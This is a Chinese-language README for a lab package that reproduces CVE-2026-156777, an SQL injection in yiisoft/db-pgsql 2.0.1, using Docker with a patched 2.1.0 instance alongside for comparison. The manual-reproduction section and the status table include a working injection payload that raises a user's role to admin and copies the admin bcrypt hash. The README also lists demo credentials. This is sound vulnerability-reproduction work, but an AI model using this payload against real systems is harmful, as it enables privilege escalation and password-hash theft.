# yiisoft/db-pgsql 2.0.1 —— 复现镜像 + CVE-2026-156777 复现交付

本目录是交付根目录。包含一个基于 `yiisoft/db-pgsql` **2.0.1**（PHP + PostgreSQL 驱动）的复现镜像
（`role=repro`）与一条漏洞复现三件套（PoC / PCAP / 报告）：

- `CVE-2026-156777`（CWE-89，CVSS 3.1 **8.1 HIGH**）：`MultiRangeValueBuilder::build()` 把
  PostgreSQL multirange 数组元素直接 `implode` 拼进单引号 SQL 字面量，未转义、未参数绑定。
  认证用户控制传入 `insert()/insertBatch()/update()/upsert()` 的数组值即可闭合字面量并追加 SQL，
  修改自己的 `role` 或复制 `password_hash` 等。修复版 2.1.0（提交
  `5852a11d1da5eb4805a4df41df0d85fa113cb75d`，GHSA-vg8m-wx3q-gxx9）改为参数绑定。
- 受影响范围按公告为 `>=2.0.0, <2.1.0`；本镜像固定受影响 tag **2.0.1**（公告源码链接即 2.0.1），
  并在同一镜像内并列放置 **2.1.0** 修复版实例作为对照（端口 8081）。

交付契约与证据：

- `MANIFEST.json` —— 镜像 digest、tar_sha256/tar_bytes、CVE 条目、nonce、PCAP sha256/帧数
- `REPORT-CVE-2026-156777.md` —— 漏洞复现报告
- `poc/cve-2026-156777.py` —— 可独立运行的 PoC（末行 `REPRO_VERDICT:`）
- `evidence/CVE-2026-156777.pcap` + `SHA256SUMS` + `MAP.tsv`
- `docs/CVE-2026-156777-nvd-candidates.md` —— NVD/CVE.org 扩展检索候选文档
  （通道 `api+cveorg`，已选 0 条）
- `yiisoft-db-pgsql_2.0.1.tar` —— 镜像交付物（校验以 MANIFEST 的 `tar_sha256`/`tar_bytes` 为准）

## 状态

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-156777 | PASS | 106 | evidence/CVE-2026-156777.pcap | poc/cve-2026-156777.py | REPORT-CVE-2026-156777.md | yiisoft/db-pgsql 2.0.1: authenticated user (role=user, /api/admin/users 403 control) POST /api/me/availability ranges=["[1,5]}', role='admin', bio='PWNED-RV-8fc3194822fc403863ea54e3-'\|\|(SELECT password_hash FROM users WHERE username='admin')\|\|'"] -> 200; /api/me role escalated user->admin, bio contains admin bcrypt hash prefixed PWNED-RV-8fc3194822fc403863ea54e3- copied via scalar subquery (admin_hash_match=True); /api/admin/users now 200 with all users; fixed 2.1.0 same payload -> 500 'malformed multirange literal', role stays user, admin 403 |

总计 1 条：PASS=1 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->

## 导入镜像

```bash
# 1) 校验交付的 tar（校验和以 MANIFEST.json 的 tar_sha256 / tar_bytes 为准）
sha256sum *.tar
python3 -c "import json;m=json.load(open('MANIFEST.json'));i=m['image'];print(i['tar_sha256'], i['tar_bytes'], i['digest'])"

# 2) 导入
docker load -i yiisoft-db-pgsql_2.0.1.tar
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep 'yiisoft-db-pgsql:2.0.1$' | head -1)
echo "$IMG"
docker image inspect --format '{{.Id}}' "$IMG"   # 应等于 MANIFEST 的 image.digest
```

说明：本地构建标签带本机私有命名空间前缀（见 `docker images` 输出与 tar 内 RepoTags），MANIFEST 的
`image.tag` 只记录 `yiisoft-db-pgsql:2.0.1` 这段仓库名:版本，导入后按上面的 `grep` 取实际镜像名即可。

## 镜像构成（与上游的差异）

- 基础镜像 `debian:bookworm-slim`（经本机镜像加速器拉取）；apt 安装
  `php8.2-cli` / `php8.2-pgsql` / `php8.2-mbstring` / `php8.2-xml` / `php8.2-curl`、`composer 2.5.5`、
  `postgresql 15` / `postgresql-contrib`、`unzip`。
- 两套 Composer 依赖（`--no-dev`，构建期 `composer install`）：
  - `/app/vuln`：`yiisoft/db-pgsql 2.0.1` + `yiisoft/db 2.0.1` + `yiisoft/cache 3.2.0`（受影响）
  - `/app/fixed`：`yiisoft/db-pgsql 2.1.0` + `yiisoft/db 2.1.0` + `yiisoft/cache 3.2.0`（修复对照）
- 构建材料归档在兄弟目录 `<项目>_build/docker/`（`Dockerfile`、`app.php`、`seed.php`、
  `entrypoint.sh`、`composer-vuln.json`、`composer-fixed.json`），不属交付物。
- `/app/app.php` —— 最小 “profile-service” HTTP API（PHP 内置服务器路由脚本），每个端点把请求头
  `X-Repro-Nonce` 回显进响应 JSON 的 `nonce` 字段（证据绑定用）：
  - `GET /healthz` —— 存活 + 版本（回显 `db_pgsql` 版本与 `variant`）
  - `POST /api/register` —— 注册普通用户（`role=user`），返回 `api_token`
  - `GET /api/me` —— 需要 `X-Api-Token`，返回自己的 `id/username/role/bio/availability`
  - `POST /api/me/availability` —— 需要 `X-Api-Token`，JSON 形如 `{"ranges":["[1,5]","[10,20)"]}`，
    控制器把它原样交给 `db()->createCommand()->update('users', ['availability' => $ranges], ['id' => $userId])`
    （`users.availability` 为 `int4multirange`）——漏洞触发点
  - `GET /api/admin/users` —— 需要 `role=admin`，返回全部用户含 `password_hash`
- `/app/entrypoint.sh`：启动 PostgreSQL 15 → 建 `appuser` / `appdb` → `seed.php` 建表+种子
  （`admin` role=admin、`alice` role=user）→ 起两个 `php -S`：
  - 容器 `8080` → `APP_VENDOR=/app/vuln/vendor`（**vulnerable，2.0.1**）
  - 容器 `8081` → `APP_VENDOR=/app/fixed/vendor`（**fixed，2.1.0 对照**）

## 启动与访问

```bash
docker run -d --name yiisoft_pgsql_repro \
  -p 127.0.0.1:18100:8080 -p 127.0.0.1:18101:8081 \
  "$IMG"

curl -sS --noproxy '*' http://127.0.0.1:18100/healthz   # {"ok":true,...,"db_pgsql":"2.0.1",...}
curl -sS --noproxy '*' http://127.0.0.1:18101/healthz   # {"ok":true,...,"db_pgsql":"2.1.0",...}
```

访问宿主机映射端口务必带 `--noproxy '*'`（或像 PoC 那样显式禁用代理）。

一键动态验证（抓包 + nonce 绑定 + 回写 MANIFEST）：

```bash
bash <kit>/scripts/repro-verify.sh poc/cve-2026-156777.py \
    --target http://127.0.0.1:18100 --cve CVE-2026-156777 \
    --capture-port 18100 --iface lo --force --update-manifest --project "$PWD"
```

PoC 默认用 `--target` 同一主机的下一个端口（18101）作为 2.1.0 修复版对照；
也可用 `--fixed-target` 或环境变量 `FIXED_TARGET` 显式指定。

手工最小复现：

```bash
V=http://127.0.0.1:18100
# 1) 控制组：无 token 401；注册普通用户
curl --noproxy '*' -sS -i "$V/api/me" | head -1                         # 401
TOK=$(curl --noproxy '*' -sS -X POST "$V/api/register" -H 'Content-Type: application/json' \
      -d '{"username":"attacker-demo","password":"Passw0rd!2026"}' \
      | sed -n 's/.*"api_token":"\([^"]*\)".*/\1/p')
curl --noproxy '*' -sS -i "$V/api/admin/users" -H "X-Api-Token: $TOK" | head -1   # 403
# 2) 正常输入不越权
curl --noproxy '*' -sS -X POST "$V/api/me/availability" -H "X-Api-Token: $TOK" \
  -H 'Content-Type: application/json' -d '{"ranges":["[1,5]","[10,20)"]}'
# 3) 恶意数组元素（注意元素末尾有一个空格，使 trim() 不剥掉结尾单引号）
curl --noproxy '*' -sS -X POST "$V/api/me/availability" -H "X-Api-Token: $TOK" \
  -H 'Content-Type: application/json' \
  -d '{"ranges":["[1,5]}'"'"', role='"'"'admin'"'"', bio='"'"'PWNED-demo-'"'"'||(SELECT password_hash FROM users WHERE username='"'"'admin'"'"')||'"'"' "]}'
curl --noproxy '*' -sS "$V/api/me" -H "X-Api-Token: $TOK"              # role=admin，bio 含 admin bcrypt
curl --noproxy '*' -sS -i "$V/api/admin/users" -H "X-Api-Token: $TOK" | head -1   # 200
# 4) 修复版 2.1.0 同一 payload -> 500 malformed multirange literal，role 仍 user
```

## 默认凭据

这是实验镜像，**仅供本机/隔离环境验证，严禁暴露公网或不可信网络**。镜像内预置：

- PostgreSQL 账号：`appuser` / `app_password_2026`（库 `appdb`，本机 127.0.0.1:5432）
- 应用种子用户（`/app/seed.php`）：
  - `admin` / `Admin#2026`（`role=admin`，`api_token=tok-admin-9f3c1a7e5b2d4c60a1b2`）
  - `alice` / `Alice#2026`（`role=user`，`api_token=tok-alice-2a6d8e0f4b1c9e73d4e5`）
- 上述口令与 token 仅用于演示/对照，不用于任何生产环境。

## 已知现象（非缺陷，避免误判镜像坏了）

1. **`int4range` 会被 PostgreSQL 规范化**：`[1,5]` 存回后显示为 `[1,6)`（整数范围上界为开区间
   的规范形式），所以正常 ranges 的 `availability` 是 `{[1,6),[10,20)}`，不是输入原文。
2. **恶意 payload 在 2.1.0 上返回 500 且错误里 `''` 成对**：这是 PDO 模拟准备（emulated prepares）
   的错误文本转义；实际 SQL 是 `"availability"=?` 绑定参数（见错误里的
   `CONTEXT: unnamed portal parameter $1 = '...'`），PostgreSQL 拒绝 `malformed multirange literal`，
   UPDATE 未执行。
3. **每个 PoC 运行都会注册一个新用户**（`attacker-xxxxxx`），重复运行不会相互影响；
   容器重建后数据库恢复为 2 个种子用户。
4. 宿主机端口是显式映射的 18100/18101；重建容器时可自行改端口，PoC 的 `--fixed-target` 需对应调整。

## 清理

```bash
docker rm -f yiisoft_pgsql_repro
```
